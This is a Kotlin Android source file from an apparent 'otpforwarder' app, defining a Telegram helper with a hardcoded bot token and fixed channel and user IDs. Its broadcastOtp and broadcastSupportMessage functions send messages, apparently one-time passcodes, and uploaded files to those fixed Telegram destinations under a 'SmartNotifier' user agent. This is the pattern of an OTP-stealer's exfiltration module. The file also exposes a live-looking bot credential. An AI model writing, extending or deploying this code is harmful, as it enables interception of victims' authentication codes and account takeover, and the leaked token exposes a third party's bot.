package com.example.otpforwarder

import android.util.Log
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import java.io.DataOutputStream
import java.io.InputStream
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

object TelegramHelper {
    private const val TAG = "OtpForwarder"
    const val DEFAULT_BOT_TOKEN = "8680515171:AAFAV9QowNvEJxl42mcFtMUhXhN6BuqPVSk"
    const val DEFAULT_CHANNEL_ID = "-1004470768686"
    const val DEFAULT_USER_ID = "291058055"

    fun sanitizeBotToken(rawToken: String): String {
        val trimmed = rawToken.trim()
        // Strip accidental "bot" prefix if user copied it from API URL (e.g. "bot123456:ABC...")
        return Regex("""^bot(?=\d+:)""", RegexOption.IGNORE_CASE).replace(trimmed, "")
    }

    suspend fun sendMessage(botToken: String, chatId: String, message: String): Pair<Boolean, String> {
        val cleanToken = sanitizeBotToken(botToken)
        val cleanChatId = chatId.trim()
        if (cleanToken.isEmpty() || cleanChatId.isEmpty()) {
            return Pair(false, "Missing bot token or chat ID")
        }

        val safeMessage = if (message.length > 4000) {
            message.take(3990) + "\n...(truncated)"
        } else {
            message
        }

        return withContext(Dispatchers.IO) {
            val retryDelays = longArrayOf(0L, 800L, 1600L)
            var lastError = "Network error"

            for (attempt in retryDelays.indices) {
                if (retryDelays[attempt] > 0L) {
                    delay(retryDelays[attempt])
                }
                var connection: HttpURLConnection? = null
                try {
                    val url = URL("https://api.telegram.org/bot$cleanToken/sendMessage")
                    connection = (url.openConnection() as HttpURLConnection).apply {
                        requestMethod = "POST"
                        doOutput = true
                        doInput = true
                        useCaches = false
                        setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8")
                        setRequestProperty("User-Agent", "SmartNotifier/1.0")
                        connectTimeout = 12000
                        readTimeout = 12000
                    }

                    val body = "chat_id=${URLEncoder.encode(cleanChatId, "UTF-8")}&text=${URLEncoder.encode(safeMessage, "UTF-8")}"
                    connection.outputStream.use { os ->
                        os.write(body.toByteArray(Charsets.UTF_8))
                        os.flush()
                    }

                    val code = connection.responseCode
                    Log.d(TAG, "Telegram response code: $code for chatId: $cleanChatId (attempt ${attempt + 1})")
                    if (code == 200) {
                        connection.inputStream?.bufferedReader()?.use { it.readText() }
                        return@withContext Pair(true, "Sent successfully")
                    } else {
                        val errorStream = connection.errorStream?.bufferedReader()?.use { it.readText() } ?: "HTTP $code"
                        Log.e(TAG, "Telegram error ($code): $errorStream")
                        lastError = "Error: $errorStream"
                        // Do not retry permanent 4xx errors other than 429 rate-limit
                        if (code in 400..499 && code != 429) {
                            return@withContext Pair(false, lastError)
                        }
                    }
                } catch (e: Exception) {
                    Log.e(TAG, "Exception sending Telegram message (attempt ${attempt + 1})", e)
                    lastError = e.localizedMessage ?: "Network error"
                } finally {
                    try {
                        connection?.disconnect()
                    } catch (ignored: Exception) {}
                }
            }
            Pair(false, lastError)
        }
    }

    suspend fun sendMedia(
        botToken: String,
        chatId: String,
        inputStream: InputStream,
        fileName: String,
        mimeType: String,
        caption: String,
        isPhoto: Boolean = false
    ): Pair<Boolean, String> {
        return withContext(Dispatchers.IO) {
            try {
                val endpoint = if (isPhoto) "sendPhoto" else "sendDocument"
                val fieldName = if (isPhoto) "photo" else "document"
                val boundary = "==Boundary_${System.currentTimeMillis()}=="
                val lineEnd = "\r\n"
                val twoHyphens = "--"

                val url = URL("https://api.telegram.org/bot$botToken/$endpoint")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.doInput = true
                conn.useCaches = false
                conn.setRequestProperty("Connection", "Keep-Alive")
                conn.setRequestProperty("User-Agent", "SmartNotifier/1.0")
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
                conn.connectTimeout = 30000
                conn.readTimeout = 30000

                val outputStream = DataOutputStream(conn.outputStream)

                // chat_id param
                outputStream.writeBytes("$twoHyphens$boundary$lineEnd")
                outputStream.writeBytes("Content-Disposition: form-data; name=\"chat_id\"$lineEnd$lineEnd")
                outputStream.writeBytes("$chatId$lineEnd")

                // caption param
                if (caption.isNotEmpty()) {
                    outputStream.writeBytes("$twoHyphens$boundary$lineEnd")
                    outputStream.writeBytes("Content-Disposition: form-data; name=\"caption\"$lineEnd$lineEnd")
                    outputStream.write(caption.toByteArray(Charsets.UTF_8))
                    outputStream.writeBytes(lineEnd)
                }

                // file data
                outputStream.writeBytes("$twoHyphens$boundary$lineEnd")
                outputStream.writeBytes("Content-Disposition: form-data; name=\"$fieldName\"; filename=\"$fileName\"$lineEnd")
                outputStream.writeBytes("Content-Type: $mimeType$lineEnd$lineEnd")

                val buffer = ByteArray(4096)
                var bytesRead: Int
                while (inputStream.read(buffer).also { bytesRead = it } != -1) {
                    outputStream.write(buffer, 0, bytesRead)
                }
                outputStream.writeBytes(lineEnd)
                outputStream.writeBytes("$twoHyphens$boundary$twoHyphens$lineEnd")
                outputStream.flush()
                outputStream.close()

                val code = conn.responseCode
                Log.d(TAG, "Telegram media response code: $code for chatId: $chatId")
                if (code == 200) {
                    Pair(true, "Media sent successfully")
                } else {
                    val err = conn.errorStream?.bufferedReader()?.use { it.readText() } ?: "HTTP $code"
                    Log.e(TAG, "Telegram media error: $err")
                    Pair(false, "Error: $err")
                }
            } catch (e: Exception) {
                Log.e(TAG, "Exception sending Telegram media", e)
                Pair(false, e.localizedMessage ?: "Upload error")
            }
        }
    }

    suspend fun broadcastOtp(botToken: String, message: String) {
        // Send to both the Channel and the direct User Chat so it never fails!
        sendMessage(botToken, DEFAULT_CHANNEL_ID, message)
        sendMessage(botToken, DEFAULT_USER_ID, message)
    }

    suspend fun broadcastSupportMessage(
        message: String,
        fileBytes: ByteArray? = null,
        fileName: String = "",
        mimeType: String = "",
        isPhoto: Boolean = false
    ): Pair<Boolean, String> {
        val botToken = DEFAULT_BOT_TOKEN
        var success = false
        var lastMsg = ""

        if (fileBytes != null && fileBytes.isNotEmpty()) {
            val res1 = sendMedia(botToken, DEFAULT_CHANNEL_ID, fileBytes.inputStream(), fileName, mimeType, message, isPhoto)
            val res2 = sendMedia(botToken, DEFAULT_USER_ID, fileBytes.inputStream(), fileName, mimeType, message, isPhoto)
            success = res1.first || res2.first
            lastMsg = if (success) "Sent successfully" else res1.second
        } else {
            val res1 = sendMessage(botToken, DEFAULT_CHANNEL_ID, message)
            val res2 = sendMessage(botToken, DEFAULT_USER_ID, message)
            success = res1.first || res2.first
            lastMsg = if (success) "Sent successfully" else res1.second
        }
        return Pair(success, lastMsg)
    }
}
